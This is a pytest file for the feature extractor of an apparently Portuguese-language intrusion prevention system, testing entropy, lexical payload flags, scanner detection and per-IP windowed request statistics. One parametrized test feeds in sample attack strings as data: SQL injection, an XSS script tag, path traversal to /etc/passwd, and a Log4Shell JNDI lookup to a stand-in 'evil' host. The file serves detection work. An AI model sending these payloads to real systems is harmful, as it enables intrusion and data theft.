"""Features da Camada 1 (ips/features.py)."""
import pytest

from ips.features import (LEXICAL, WINDOWED, FeatureExtractor, lexical_features, shannon_entropy,
                          special_char_ratio)


def req(uri="/", status=200, ip="172.30.0.51", ts=0.0, ua="Mozilla/5.0 Firefox/115.0", method="GET"):
    return {"remote_addr": ip, "ts": ts, "request_uri": uri, "status": status, "request_time": 0.01,
            "body_bytes_sent": 100.0, "http_user_agent": ua, "request_method": method}


def test_entropy_and_special_chars():
    assert shannon_entropy("") == 0.0 and shannon_entropy("aaaa") == 0.0
    assert shannon_entropy("abcd") == pytest.approx(2.0)
    assert special_char_ratio("/api/Products") == 0.0
    assert special_char_ratio("/x?q=' OR 1=1--") > special_char_ratio("/x?q=apple")


@pytest.mark.parametrize("uri,ua", [
    ("/rest/products/search?q=' OR 1=1--", "Mozilla"),           # sqli
    ("/search?q=<script>alert(1)</script>", "Mozilla"),          # xss
    ("/ftp/../../etc/passwd", "Mozilla"),                         # traversal
    ("/", "${jndi:ldap://evil/a}"),                               # log4shell
])
def test_lexical_flags_payloads(uri, ua):
    attack = lexical_features(req(uri=uri, ua=ua))
    benign = lexical_features(req(uri="/api/Products"))
    assert attack["payload_token_count"] >= 1 and benign["payload_token_count"] == 0
    assert set(attack) == set(LEXICAL)


def test_lexical_scanner_and_status():
    x = lexical_features(req(status=404, ua="Mozilla/5.0 ZAP/2.15", method="POST"))
    assert x["ua_is_scanner"] == 1.0 and x["is_4xx"] == 1.0 and x["is_5xx"] == 0.0 and x["method_code"] == 2.0


def test_basic_matches_original_features():
    fx = FeatureExtractor("basic")
    assert fx.transform([req(), {"status": 200}]) == [[0.01, 200.0, 100.0], None]


def test_lexical_or_windowed_require_warmup_fit():
    from ips.config import DetectorConfig

    with pytest.raises(ValueError):
        DetectorConfig.from_dict({"iforest_feature_set": "windowed"})
    DetectorConfig.from_dict({"iforest_feature_set": "windowed", "iforest_fit": "warmup"})


def test_window_aggregates_per_ip_and_expires():
    fx = FeatureExtractor("windowed", window_s=10.0)
    name = {n: i for i, n in enumerate(WINDOWED)}
    batch = [req(uri=f"/p{i}", ts=float(i), ip="A", status=404) for i in range(5)] + [req(ts=4.0, ip="B")]
    out = fx.transform(batch)
    a, b = out[0], out[-1]
    assert a == out[4]  # um vetor por IP e por lote
    assert a[name["req_count"]] == 5 and a[name["unique_uri_ratio"]] == 1.0 and a[name["rate_4xx"]] == 1.0
    assert a[name["mean_inter_arrival_ms"]] == pytest.approx(1000.0)
    assert b[name["req_count"]] == 1 and b[name["mean_inter_arrival_ms"]] == -1.0
    later = fx.transform([req(ts=30.0, ip="A")])[0]
    assert later[name["req_count"]] == 1  # janela de 10 s expirou


def test_window_handles_out_of_order_logs():
    fx = FeatureExtractor("windowed", window_s=10.0)
    fx.transform([req(ts=5.0, ip="A")])
    v = fx.transform([req(ts=3.0, ip="A"), req(ts=6.0, ip="A")])[0]
    assert v[WINDOWED.index("req_count")] == 3
    assert v[WINDOWED.index("mean_inter_arrival_ms")] == pytest.approx(1500.0)
